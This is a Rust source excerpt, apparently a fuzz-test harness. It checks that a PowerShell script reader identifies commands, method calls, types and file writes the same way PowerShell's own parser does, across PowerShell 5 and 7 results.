fn unseen(answer: &Answer) -> Option<String> {
    let script = read(&answer.text);
    if script.lost {
        return None;
    }
    let commands = serde_json::json!({ "errors": 0, "commands": answer.commands }).to_string();
    let (mut theirs, mut ours) = (theirs(&commands)?, ours(&answer.text)?);
    if !answer.methods.is_empty() {
        // What a method does is told as a command's, where the parser sees none.
        ours.retain(|ours| theirs.iter().any(|theirs| is_like(ours, theirs)));
    }
    let calls = script.why.contains(&CALLS);
    let of_values = |name: &String| {
        let name = name.to_lowercase();
        let name = name.strip_prefix("system.").unwrap_or(&name);
        OF_VALUES.contains(&name.trim_end_matches(['[', ']', ',']))
    };
    let of_texts = |name: &String| {
        let name = name.to_lowercase();
        OF_TEXTS.contains(&name.as_str()) || name == "round" && answer.text.contains("[math]::")
    };
    ours.retain(|ours| {
        let same = theirs.iter().position(|theirs| is_like(ours, theirs));
        same.map(|at| theirs.remove(at)).is_none()
    });
    if !(ours.is_empty() && theirs.is_empty()) {
        Some(format!("ours {ours:?}\n   theirs {theirs:?}"))
    } else if !calls && !answer.methods.iter().all(of_texts) {
        Some(format!("calls {:?}", answer.methods))
    } else if !calls && !answer.types.iter().all(of_values) {
        Some(format!("makes {:?}", answer.types))
    } else if answer.files > 0
        && !answer.text.contains(">nul")
        && script.calls.iter().all(|call| call.over.is_empty())
    {
        Some("writes a file".into())
    } else {
        None
    }
}

/// Whether the reader told a command as PowerShell's parser did, or knew less of a word (`<x>`).
fn is_like(ours: &str, theirs: &str) -> bool {
    let apart = |command: &str| -> (Vec<String>, Vec<String>) {
        let (over, words): (Vec<_>, Vec<_>) = command
            .split('|')
            .filter(|word| *word != ">nul")
            .map(str::to_owned)
            .partition(|word| word.starts_with('>'));
        // A file is named as a path is.
        let path = |over: &String| over.replace('\\', "/").replacen("./-", "-", 1);
        let mut over: Vec<_> = over.iter().map(path).collect();
        over.sort();
        (words, over)
    };
    let ((ours, into), (theirs, theirs_into)) = (apart(ours), apart(theirs));
    let like = |ours: &[String], theirs: &[String]| {
        let mut words = ours.iter().zip(theirs);
        ours.len() == theirs.len()
            && words.all(|(ours, theirs)| {
                ours == theirs
                    || ["<x>", "><x>"].contains(&ours.as_str())
                    || ours == "{}" && theirs == "<x>"
            })
    };
    like(&ours, &theirs) && like(&into, &theirs_into)
}

/// The reader against PowerShell's own parser, over texts made at random (`fuzz/powershell`; its answers hang on the
/// run of `powershell-fuzz.yml`, a folder of them is named by `GLUT_PS_ANSWERS`).
#[test]
#[ignore = "needs the answers of PowerShell's parser"]
fn bent_texts_hide_nothing_from_the_reader() {
    IS_THE_SHELL.set(true);
    let folder = std::env::var_os("GLUT_PS_ANSWERS").expect("GLUT_PS_ANSWERS names their folder");
    let parts = std::fs::read_dir(folder).unwrap();
    let (mut asked, mut given_up, mut wrong) = (0, 0, Vec::new());
    for part in parts.map(|part| part.unwrap().path()) {
        let mut texts: std::collections::BTreeMap<String, Vec<(&str, Option<String>)>> =
            Default::default();
        for (of, file) in [("5", "answers-5.jsonl"), ("7", "answers-7.jsonl")] {
            let answers = std::fs::read_to_string(part.join(file)).unwrap();
            for line in answers.lines() {
                let answer: Answer = serde_json::from_str(line).unwrap();
                let said = unseen(&answer);
                texts.entry(answer.text).or_default().push((of, said));
            }
        }
        for (text, said) in texts {
            asked += 1;
            given_up += usize::from(read(&text).lost);
            // Where the two read it differently, either will do, but for one that would run unasked.
            let reads = reads(&text);
            if !reads && said.iter().any(|(_, said)| said.is_none()) {
                continue;
            }
            for (of, said) in said {
                if let Some(said) = said {
                    let how = if reads { "READS " } else { "" };
                    wrong.push(format!("{how}{of} {text:?}\n   {said}"));
                }
            }
        }
    }
    println!(
        "{asked} texts, given up on {given_up}, told otherwise {}",
        wrong.len()
    );
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
